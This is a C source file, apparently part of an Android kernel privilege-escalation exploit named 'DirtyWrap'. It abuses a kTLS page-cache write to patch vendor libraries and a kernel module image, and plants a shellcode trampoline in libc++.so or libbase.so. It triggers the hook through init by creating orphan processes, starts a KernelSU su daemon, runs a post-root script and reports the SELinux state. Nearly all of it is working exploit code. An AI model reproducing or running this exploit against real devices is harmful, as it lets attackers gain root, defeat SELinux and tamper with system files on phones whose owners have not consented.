        struct DwRegion *r = &g_regions[i];
        unsigned char *cur;
        int same;

        if (!r->patched) continue;
        if (r->restore_gate && access(r->restore_gate, F_OK) != 0) {
            /* The kernel has not finished reading this image, so writing the
             * original bytes back now could hand it a half-patched module.
             * Leaving our copy in the cache is the safe state; a reboot or the
             * next boot's cache eviction clears it. */
            printf("skipping restore of %s+0x%zx: %s is absent, so the module "
                   "load may still be in flight\n", r->path, r->off,
                   r->restore_gate);
            clean = 0;
            continue;
        }
        printf("restoring %s+0x%zx (%zu bytes)\n", r->path, r->off, r->len);
        if (patch_file_dw(r->path, (const char *)r->orig, r->len, r->off,
                          r->use_helper) != 0) {
            printf("restore write failed for %s+0x%zx\n", r->path, r->off);
            clean = 0;
            continue;
        }
        cur = malloc(r->len ? r->len : 1);
        if (!cur) { clean = 0; continue; }
        if (r->use_helper) {
            same = read_vendor_content((off_t)r->off, cur, (int)r->len) == 0;
        } else {
            int fd = open(r->path, O_RDONLY);
            same = 0;
            if (fd >= 0) {
                same = pread(fd, cur, r->len, (off_t)r->off) == (ssize_t)r->len;
                close(fd);
            }
        }
        if (!same || memcmp(cur, r->orig, r->len) != 0) {
            printf("restore verification failed for %s+0x%zx\n", r->path, r->off);
            clean = 0;
        } else {
            r->patched = 0;
        }
        free(cur);
    }
    return clean ? 0 : -1;
}

static void dw_regions_free(void) {
    int i;
    for (i = 0; i < g_region_count; i++) {
        free(g_regions[i].orig);
        g_regions[i].orig = NULL;
    }
    g_region_count = 0;
}

static void cleanup(void) {
    printf("\n=== cleanup ===\n");
    if (g_region_count > 0 && dw_regions_restore() != 0) {
        printf("cleanup: page cache may still hold patched bytes "
               "(reboot is the authoritative reset)\n");
    }
    dw_regions_free();
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);


static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);
    uint32_t hook_insn, jmpback;

    size_t padded = ((size_t)stage_len + 15u) & ~(size_t)15u;

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); return 1;
    }
    if (shell_off + padded < shell_off || hook_off + 16 < hook_off) {
        printf("invalid offsets for %s\n", lib); return -1;
    }
    if (shell_off + padded > (uint64_t)INT64_MAX) {
        printf("shellcode offset out of range for %s\n", lib); return -1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%zu\n", hook_off, shell_off, padded);

    /* Never relocate a PC-relative instruction: the copy in the cave would
     * reference the cave, not the original address. */
    if (!dw_insn_relocatable(first_insn)) {
        printf("%s+0x%lx: first instruction 0x%08x is PC-relative; "
               "refusing to relocate it\n", lib, hook_off, first_insn);
        return -1;
    }

    /* Encoded with a range check rather than masked: a masked immediate
     * silently jumps somewhere else when the two sites are too far apart. */
    if (dw_encode_branch(hook_off, shell_off + start_delta, &hook_insn) != 0 ||
        dw_encode_branch(shell_off + stage_len - 4, hook_off + 4, &jmpback) != 0) {
        printf("%s: hook/cave branch out of range\n", lib);
        return -1;
    }

    if (first_insn == hook_insn) {
        /* We cannot prove this is our payload (a stale patch from another
         * build or run could have the same branch), so treat it as refuse. */
        printf("%s already has a branch at the hook site; refusing to stack a second hook\n", lib);
        return -1;
    }
    char *buf = calloc(1, padded);
    if (!buf) return -1;
    memcpy(buf, stage_data, stage_len);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    /* Save/restore aligned 16-byte blocks. The snapshots live in the patch
     * transaction, so cleanup() puts these bytes back like every other
     * region instead of relying on a reboot. */
    uint64_t tramp_aligned = hook_off & ~(uint64_t)15;
    uint32_t tramp_pos = (uint32_t)(hook_off & 15u);
    uint8_t tramp_blk[16];
    /* Do not install a hook we cannot uninstall. */
    if (tramp_pos + 4 > 16) { free(buf); return -1; }
    {
        int fd = open(lib, O_RDONLY);
        ssize_t tn;
        if (fd < 0) {
            printf("open %s failed: %s\n", lib, strerror(errno));
            free(buf); return -1;
        }
        tn = pread(fd, tramp_blk, 16, (off_t)tramp_aligned);
        close(fd);
        if (tn != 16) {
            printf("pread trampoline failed for %s: %zd/16\n", lib, tn);
            free(buf); return -1;
        }
    }
    memcpy(&tramp_blk[tramp_pos], &hook_insn, 4);

    {
        int shell_region = dw_region_register(lib, (size_t)shell_off, padded, 0);
        int tramp_region = dw_region_register(lib, (size_t)tramp_aligned, 16, 0);
        if (shell_region < 0 || tramp_region < 0) {
            /* The cave is patched first; if its snapshot failed nothing has
             * been written yet and the caller sees a clean refuse. */
            printf("cannot snapshot %s hook regions\n", lib);
            free(buf);
            return -1;
        }
        restore->valid = 1;

        printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
        if (dw_region_patch(shell_region, buf) != 0) {
            printf("patch: %s shellcode patch failed\n", lib);
            free(buf);
            return -1;
        }
        printf("patch: %s <- trampoline (16 bytes @ %#llx, word +%u)\n",
               lib, (unsigned long long)tramp_aligned, tramp_pos);
        if (dw_region_patch(tramp_region, (const char *)tramp_blk) != 0) {
            printf("patch: %s trampoline patch failed\n", lib);
            free(buf);
            return -1;
        }
    }
    free(buf);
    return 0;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void) {
    static const char *const candidates[] = {
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        /* The crash_dump bridge does the actual open/read from its domain;
         * keep upstream's F_OK probe and its three candidates. */
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return NULL;
}

static int setup(void) {
    if (preflight_paths() != 0) return 2;
    {
        /* All kernel-side markers are shared flat /dev files. Give each run
         * a unique tag (pid alone can repeat after a reboot) so stale
         * /dev/df*, /dev/dwdone* and /dev/dwfail* files cannot mask this run. */
        static const char hex[] = "0123456789abcdef";
        unsigned int v = (unsigned int)getpid() * 2654435761u;
        int r = open("/dev/urandom", O_RDONLY | O_CLOEXEC);
        if (r >= 0) {
            unsigned int rnd = 0;
            if (read(r, &rnd, sizeof(rnd)) == (ssize_t)sizeof(rnd)) v ^= rnd;
            close(r);
        }
        for (int i = 0; i < 8; i++) g_run_tag[i] = hex[(v >> ((7 - i) * 4)) & 0xf];
        g_run_tag[8] = '\0';
    }

    const char *ko_target = detect_ko_target();
    if (!ko_target) {
        printf("ERROR: no candidate vendor .so found for the module image "
               "(need an existing vendor candidate)\n");
        return 2;
    }
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';

    /* per-run mutex path: the previous run's /dev/df would otherwise
     * permanently block the shellcode (O_EXCL) until reboot. */
    char *mutex_path = libcxx_data + libcxx_mutex_off;
    snprintf(mutex_path, 16, "/dev/df%s", g_run_tag);
    if (access(mutex_path, F_OK) == 0)
        unlink(mutex_path); /* stale mutex from an old run/boot blocks O_EXCL */

    /* /dev/dfm0 is the "kernel finished reading the module image" marker and
     * doubles as the gate on restoring that image. A leftover copy from an
     * earlier run in the same boot would let cleanup write the image back
     * while this run's init_module is still reading it, so clear it here: the
     * marker must come from this run's module. */
    unlink("/dev/dfm0");

    /* tell bootstrap which completion marker to create */
    char conf_path[160];
    snprintf(conf_path, sizeof(conf_path), "%s/dwroot.conf", g_stage);
    int cfd = open(conf_path, O_WRONLY | O_APPEND);
    if (cfd >= 0) {
        char line[64];
        int n = snprintf(line, sizeof(line), "run_id=%s\n", g_run_tag);
        write(cfd, line, (size_t)n);
        close(cfd);
    } else {
        printf("warning: cannot append run_id to %s: %s (only affects completion markers)\n",
               conf_path, strerror(errno));
    }

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("run tag: %s\n", g_run_tag);
    if (access("/system/bin/su", X_OK) != 0 && access("/data/adb/ksu", F_OK) != 0)
        printf("note: KernelSU/su not detected; ksud late-load will be skipped (non-fatal)\n");
    if (ktls_setup() != 0) {
        printf("ERROR: kTLS unavailable - device not vulnerable to DirtyWrap\n");
        return 2;
    }
    printf("kTLS attached (DirtyWrap primitive ready)\n");
    return 0;
}

static void dump_root_log(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return;
    printf("\n=== %s ===\n", path);
    char b[512];
    ssize_t n;
    while ((n = read(fd, b, sizeof(b))) > 0)
        fwrite(b, 1, (size_t)n, stdout);
    close(fd);
    printf("=== end ===\n");
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;
    int hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(500000);

    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading config file",                   -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading config failed",          1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/sh_ok", "root-sh: shell exec works",                        -1 },
        { "/dev/rootsh_seen", "root.sh: found by bootstrap",                -1 },
        { "/dev/rootsh_ran", "root.sh: script body executed",               -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* ignore stale markers from previous runs */
    for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++)
        if (access(markers[j].path, F_OK) == 0) seen[j] = 1;

    char done_path[64], fail_path[64];
    snprintf(done_path, sizeof(done_path), "/dev/dwdone%s", g_run_tag);
    snprintf(fail_path, sizeof(fail_path), "/dev/dwfail%s", g_run_tag);

    for (int elapsed = 0; elapsed < 30000; elapsed += 10) {
        usleep(10000);
        if (access(done_path, F_OK) == 0) { rc = 0; goto done; }
        if (access(fail_path, F_OK) == 0) { rc = 1; goto done; }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    dump_root_log("/dev/dfblog");
    dump_root_log("/dev/sh_id");
    dump_root_log("/dev/rootsh.log");
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

static int sh_run(const char *cmd) {
    pid_t p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p < 0) return -1;
    int st;
    TEMP_FAILURE_RETRY(waitpid(p, &st, 0));
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && argv[1][0] == '/') g_stage = argv[1];
    int s = setup();
    if (s != 0) return s;
    int rc = exploit();
    cleanup();
    if (rc == 0) {
        /* su is live now. Run the post-root hook as shell/app-domain root:
         * the umh/bootstrap domain (e.g. oplus_shell) cannot reach the
         * package service, but a normal shell domain can. */
        char sh_path[192];
        snprintf(sh_path, sizeof(sh_path), "%s/root.sh", g_stage);
        if (access("/system/bin/su", X_OK) == 0 && access(sh_path, F_OK) == 0) {
            printf("\n=== post-root hook ===\n");
            fflush(stdout);
            int h = -1;
            for (int i = 0; i < 8; i++) {
                char cmd[256];
                snprintf(cmd, sizeof(cmd), "/system/bin/su -c 'sh %s'", sh_path);
                h = sh_run(cmd);
                if (h == 0) break;
                usleep(1000000);   /* su may be ETXTBSY right after late-load */
            }
            printf("post-root hook exit=%d\n", h);
            dump_root_log("/dev/rootsh.log");
        }
        printf("\n=== verify ===\n");
        fflush(stdout);
        {
            /* Do not assume a su binary exists (device may have no KernelSU manager).
             * Report SELinux enforcement state directly instead. */
            int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
            char eb[8] = {0};
            if (efd >= 0) {
                ssize_t en = read(efd, eb, sizeof(eb) - 1);
                close(efd);
                if (en > 0)
                    printf("selinux enforce=%s (%s)\n", eb[0] == '0' ? "0" : "1",
                           eb[0] == '0' ? "permissive" : "enforcing");
            } else {
                printf("selinux enforce: cannot read (%s)\n", strerror(errno));
            }
        }
    }
    return rc;
}
